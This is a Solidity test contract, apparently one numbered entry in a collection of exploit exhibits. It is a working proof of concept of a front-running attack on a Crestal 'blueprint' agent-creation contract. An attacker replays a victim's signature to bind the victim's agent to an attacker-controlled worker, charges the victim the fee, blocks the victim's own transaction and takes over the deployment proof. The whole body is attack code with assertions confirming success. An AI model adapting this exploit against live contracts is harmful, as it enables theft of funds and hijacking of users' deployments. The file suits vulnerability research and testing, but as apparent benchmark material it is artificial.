// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_558_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B); // placeholder, replaced below
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = vm.addr(0xBEEF);
        address legitWorker = vm.addr(0x1234);
        address attackerWorker = vm.addr(0x5678);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // admin setup: payment token + cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds + approval for protocol fees (normal use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // victim signs intent: create agent with legitWorker
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "ipfs://victim-proposal";
        string memory url = "https://app.crestal.network";
        (bytes memory sig, ) = generateSignature(pid, proposal, url);

        // attacker front-runs: same victim signature, attacker-controlled worker
        vm.startPrank(attacker);
        bytes32 stolenRequestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, attackerWorker, url, address(mockToken), sig
        );
        vm.stopPrank();

        // the victim's agent is now bound to the ATTACKER's worker, not legitWorker
        (, address worker) = blueprint.requestDeploymentStatus(stolenRequestID);
        assertTrue(worker == attackerWorker, "worker substitution failed");
        assertEq(worker, attackerWorker, "victim agent bound to attacker worker");

        // victim paid the fee for an agent deployed by the attacker's worker
        assertEq(mockToken.balanceOf(victim), 900e18, "victim charged");
        assertEq(mockToken.balanceOf(feeWallet), 100e18, "fee collected");

        // victim's own intended transaction now reverts: projectId already exists
        vm.startPrank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                pid, proposal, legitWorker, url, address(mockToken), sig
            )
        );
        vm.stopPrank();
        assertFalse(ok, "victim tx unexpectedly succeeded");

        // and the attacker's worker can submit the proof, hijacking the deployment
        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(pid, stolenRequestID, "attacker-proof");
        assertEq(
            blueprint.getDeploymentProof(stolenRequestID), "attacker-proof", "attacker controls deployment proof"
        );
    }
}
